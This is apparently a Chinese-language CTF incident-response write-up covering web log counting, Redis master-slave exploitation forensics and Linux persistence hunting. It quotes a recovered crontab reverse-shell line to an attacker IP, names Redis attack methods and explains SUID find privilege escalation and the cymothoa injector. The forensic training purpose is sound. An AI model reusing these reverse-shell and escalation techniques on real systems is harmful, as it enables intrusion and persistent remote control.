我们需要知道当前ip访问了多少次直接通过指令

```
grep “192.168.200.2” access.log.1 | cut -d’ ’ -f1 | sort | uniq -c
```

为6555次

### 1.5

```
查看2023年8月03日8时这一个小时内有多少IP访问，提交次数:
```

通过过滤2023.08.03日期在awk提取主机第一列IP地址，再通过sort排序确保uniq可以正确合并同同类相。指令二选一两个都可以

```
 cat access.log.1 | grep "03/Aug/2023:08:" | awk '{print $1}' |sort -nr | uniq -c | wc -l

 grep "03/Aug/2023:08:" access.log.1 | awk '{print $1}' | sort |uniq
```

区别就是一个有ip显示一个没有ip显示，要注意的就是需要把时间和日期转换一下正常中文语法输入的日期并不能查到。

最后的答案为flag{5}

## 第二章日志分析-redis应急响应

### redis原理

#### 主从复制

主服务器会自动同步到从服务器，当主服务器发生宕机，主从哨兵模式会自动按照预设的优先级选举新的主服务器未设置则按照偏移量选取偏移量大的为主服务器。

Redis的主从复制是用来实现数据冗余和提高可用性的一种机制。

1、从节点发送同步请求：从节点通过发送SYNC或PSYNC命令请求与主节点同步数据。

2、全量同步：如果从节点是首次同步或与主节点的复制偏移量不匹配，主节点会执行BGSAVE命令创建一个RDB文件，并将其发送给从节点。从节点接收RDB文件并加载到内存中。

3、增量同步：在全量同步之后，主节点会将其缓冲区中的写命令持续发送给从节点，以保证数据一致性。

#### Redis的攻击手法有

- redis未授权访问漏洞
- 利用redis写webshell
- 利用“公私钥” 认证获取root权限
- 利用crontab反弹shell

crontab是用来定时执行任务的工具

### 1.1

```
通过本地 PC SSH到服务器并且分析黑客攻击成功的 IP 为多少,将黑客 IP 作为 FLAG 提交;
```

未指定 `logfile` 时，日志默认输出到 **标准输出（stdout）**，不会写入文件。

多数系统默认安装后，配置文件可能未修改，若启用文件日志，常见默认路径为 `/var/log/redis/redis-server.log`（Linux 系统）。

第一步依然是先查看日志文件，直接在/var/log里面找到了一个redis.log

我们要知道redis一般情况下主要是就是一个未授权然后主从复制原则去获取权限

可以先去查询一个redis的版本

```
redis-cli INFO | grep redis_version
```

可以查到版本号5.0.1，我们可以知道redis在4.X到5.0.5之间或者以下的版本才会出现未授权访问漏洞，也可以在日志文件里查找到版本号

往下翻找发现这个地方在进行全复制，上面一看，连接的ip是192.168.100.20，所以应该是攻击者的ip

![](./images/27.webp)

至于为什么是可以通过这串日志文件可以看出一直在尝试连接主节点，但是一直被拒绝，随后接收用户指令，切换主节点为 192.168.31.55:8888，发起连接后未显示后续结果（隐含未成功）。紧接着切换，发现连接成功，并且从节点自动重试连接该主节点，同时加载了名为exp.so的文件。

### 1.2

```
通过本地 PC SSH到服务器并且分析黑客第一次上传的恶意文件,将黑客上传的恶意文件里面的 FLAG 提交;
```

通过前面知道了加载了一个.so文件这个时候我们就可以通过查询这个文件的位置，去打开寻找。

```
find  / -type f -name exp.so
```

![](./images/28.webp)

发现全是乱码这个时候可以通过筛选flag字符串查找

```
root@ip-10-0-10-1:/# strings exp.so | grep "flag"
flag{XJ_78f012d7-42fc-49a8-8a8c-e74c87ea109b}
_flags2
_flags
root@ip-10-0-10-1:/#
```

分析实际就是根据日志，攻击者在多次执行 `SLAVEOF` 命令后，通过修改 Redis 的主从复制配置，将受害者的 Redis 实例配置为从属服务器，从而将恶意数据或命令同步到目标服务器。所以知道了他的ip和其加载的恶意文件。

### 1.3

```
通过本地 PC SSH到服务器并且分析黑客反弹 shell 的IP 为多少,将反弹 shell 的IP 作为 FLAG 提交;
```

我们可以查看一下当前用户的定时任务那一些，如果黑客通过定时任务(cron job)进行持久化攻击，他们可能会在 crontab 中留下定时执行的恶意脚本、命令或反弹 shell 的配置。因此，通过检查 `crontab -l`，很可能会发现黑客设置的定时任务，从而找到恶意活动的迹象。

```
crontab -l
```

这段 crontab -l 输出显示了一个高度可疑的定时任务，很可能是服务器被入侵后植入的恶意反向 shell 脚本，具体分析如下所示，并且通过分析知道这是典型的服务器被入侵的证据，攻击者通过定时任务每分钟尝试建立反向连接，以维持对服务器的控制。

![](./images/29.webp)

```
核心含义
*/1 * * * *：表示每分钟执行一次后面的命令（频率极高，典型的恶意行为特征）。
命令部分 /bin/sh -i >& /dev/tcp/192.168.100.13/7777 0>&1 是一个反向 shell：
/bin/sh -i：启动一个交互式的 shell。
/dev/tcp/192.168.100.13/7777：尝试连接 192.168.100.13 这台主机的 7777 端口（攻击者控制的 IP 和端口）。
>& 和 0>&1：将当前 shell 的输入、输出、错误流重定向到上述连接，使攻击者能远程控制这台服务器（获取交互式命令行权限）。
```

黑客ip即为flag{192.168.100.13}

### 1.4

```
通过本地 PC SSH到服务器并且溯源分析黑客的用户名，并且找到黑客使用的工具里的关键字符串(flag{黑客的用户-关键字符串} 注关键字符串 xxx-xxx-xxx)。将用户名和关键字符串作为 FLAG提交
```

需要知道两点是

Redis 配置：黑客利用 Redis 的未授权访问或其他漏洞，将自己的公钥写入了服务器的 ~/.ssh/authorized_keys 文件中，从而可以使用 SSH 公钥验证进行登录。

登录日志：SSH 登录日志通常会显示使用的验证方式。虽然在提供的日志中没有明确显示公钥验证，但结合 Redis 被利用的情况，可以推测黑客可能通过这种方式获取了访问权限。

查看root是否有.ssh文件存在；

```
ls -la
```

可以发现了一个.ssh文件，可以通过打开.ssh文件夹发现了一个key说明就是**公钥**

![](./images/30.webp)

用户名xj-test-user，做到这里就可以了，后面是这是个github的用户，写了一个redisgetshell的脚本，里面有个字符串

![](./images/31.webp)

通过合并得知flag为flag{xj-test-user-wow-you-find-flag}

### 1.5

```
通过本地 PC SSH到服务器并且分析黑客篡改的命令,将黑客篡改的命令里面的关键字符串作为 FLAG 提交;
```

让我们分析篡改的命令，这个时候如果没有头绪，可以直接一个一个流程走下去为：**（审查系统日志，审查命令历史，检查文件完整性，分析系统文件的时间戳和哈希值，检查系统路径中的命令，扫描系统和进程，分析网络流量和连接，检查定时任务和启动项，审查日志文件）**

这边不走流程了命令应该就在/usr/bin下找通过搜查ps文件的时候发现了问题。

```
#/bin/bash
oldifs="$IFS"
IFS='\$n'
result=$(ps_ $1 $2 $3|grep -v 'threadd' )
for v in $result;
do
        echo -e "$v\t";
done
IFS="$oldifs"
#//c195i2923381905517d818e313792d196
```

这段脚本是用来调用名为`ps_`的命令，并对其输出进行处理和过滤。

脚本解析：

#!/bin/bash 表示这是一个 Bash 脚本，用来执行后续的命令。

oldifs=”$IFS”：保存旧的字段分隔符（IFS）值。 IFS=’$n’：设置新的字段分隔符为$n（这里可能是一个笔误，正常应该是换行符\n，但写法上看起来可能是在尝试定义一个特殊分隔符）。

result=$(ps_ $1 $2 $3|grep -v ‘threadd’ )：执行 ps_ 命令，并使用 grep 命令过滤掉包含’threadd’的行，将结果存储在 result 变量中。 for v in $result;：对 $result 中的每个变量 v 进行循环处理。 echo -e “$v\t”;：输出每个变量 v，并在末尾添加一个制表符。

IFS=”$oldifs”：恢复原始的字段分隔符设置。

#//c195i2923381905517d818e313792d196：可能是用来标记或识别版本或修改的一部分。

提交注释部分发现flag正确

## 第三章 权限维持-linux权限维持-隐藏

### 1.1

```
黑客隐藏的隐藏的文件 完整路径md5
```

常见的权限维持其实就是通过后门程序来进行，再加上后门程序一般会隐藏，首先就要想到去查找隐藏文件

```
find / -name ".*"
```

通过查找隐藏文件可以发现会有很多，但是这个属于是靶场所以我们可以看到一个英语单词libprocesshider这个单词翻译过来就是进程隐藏器。然后在进程隐藏器后面放了一个.git说明可能通过git仓库来管理。

既然提示这么明显了直接去该目录下查看就行

```
cd /tmp/.temp/libprocesshider/
ls -a
```

![](./images/32.webp)

可以发现里面有一个shell.py和1.py以及一个.c文件我们都可以打开进行分析，通过分析可以知道1.py是一个这是一个典型的Python反向Shell后门程序，他的攻击类型为远程命令执行 + 持久化后门。

而.C文件是安装消息钩子和进行检测技术，就是检查硬盘大小和检查内核调试器是否在调制进程。但是他启动了一个1.py的程序。

最后则是shell.py这个脚本的目的是启动一个反弹 shell，将当前系统的命令行接口通过网络发送到远程服务器 `172.16.10.7:2220`，并在服务器上执行。这种行为通常被用来远程控制受害者的系统。

综上所述最后的绝对路径为/tmp/.temp/libprocesshider/1.py

也可以将这些程序都下载下来，丢到微步云沙箱中，直接进行分析会告诉你后门程序为**1.py**

### 1.2

```
黑客隐藏的文件反弹shell的ip+端口 {ip:port}
```

我们第一题已经将三个文件全部打开了所以我们知道了其中有两个文件是有ip信息的，一个是shell.py这个脚本的172.16.10.7:2220，一个是1.py这个脚本的114.114.114.121:9999

通过题目克知道是1.py所以flag{114.114.114.121:9999}

### 1.3

```
黑客提权所用的命令 完整路径的md5 flag{md5}
```

既然是要查看提权所用的命令那么直接去查具有suid的文件的位置就行了，一般情况suid的位置在/etc/passwd和/etc/sudoers

不过我们可以直接去搜索具有suid提权的位置

```
find / -perm -4000 -type f 2>/dev/null
和
find / -perm -u=s -type f 2>/dev/null
二选一即可
```

我就不截图了要不然blog加载速度太慢了，我直接将信息截取了

```
root@xuanji:/# find / -perm -u=s -type f 2>/dev/null
/bin/mount
/bin/ping
/bin/ping6
/bin/su
/bin/umount
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/find
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/sudo
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
```

我们查到了这些提权权限的需要特别注意一下find，因为find可以执行任意命令和脚本，这就表示会执行恶意代码，所以答案是**/usr/bin/find**

![](./images/33.webp)

因为当一个程序被设置了**SUID 权限**（即`-perm -u=s`），普通用户执行该程序时，会**临时获得程序所有者的权限**（通常是 root 权限），`find`的 SUID 权限让它能以 root 身份执行命令，黑客通过参数执行高权限操作，从而实现从普通用户到 root 的权限提升。

### 1.4

```
黑客尝试注入恶意代码的工具完整路径md5
```

一般注入工具在会有很多在usr目录下，但是我并没有查到东西，发现了有一个/opt文件夹，这个文件夹通常用来存放附加的、第三方的、非系统自带的软件包。

所以我们到该目录下去查询，发现有一个隐藏文件，发现有cymothoa这个注入工具

那么该路径就是**/opt/.cymothoa-1-beta/cymothoa**

介绍一下cymothoa

Cymothoa 是一个用于 Linux 平台的后门注入工具。 它可以将恶意的 shellcode（后门代码） 注入到正在运行的进程中，从而让攻击者在目标机器上获得命令执行权限。

### 1.5

```
使用命令运行 ./x.xx 执行该文件  将查询的 Exec****** 值 作为flag提交 flag{/xxx/xxx/xxx}
```

使用命令运行那就应该是第一题所找到的那个文件，exec的值作为flag进行提交，先了解一下什么是exec的值

在 Linux 系统中，文件的权限信息通常通过 `ls -l` 命令查看。这个命令会显示文件的详细权限信息，包括是否可以执行某个文件。而在这个上下文中提到的 `Exec`，实际上是指 **文件的执行权限**。

先运行文件

```
python3 /tmp/.temp/libprocesshider/1.py
netstat -pantu
```

![](./images/34.webp)

如果前面不敢确定ip到底是多少，现在就可以清晰的知道ip是多少了

```
which python3
ls -la /usr/bin/python3
```

查找命令的位置，也就是查找py3的位置，再通过ls -la查询列出当前目录下的 所有文件和子目录，并显示详细的权限、所有者、大小等信息。所以答案为flag{/usr/bin/python3.4}

![](./images/35.webp)
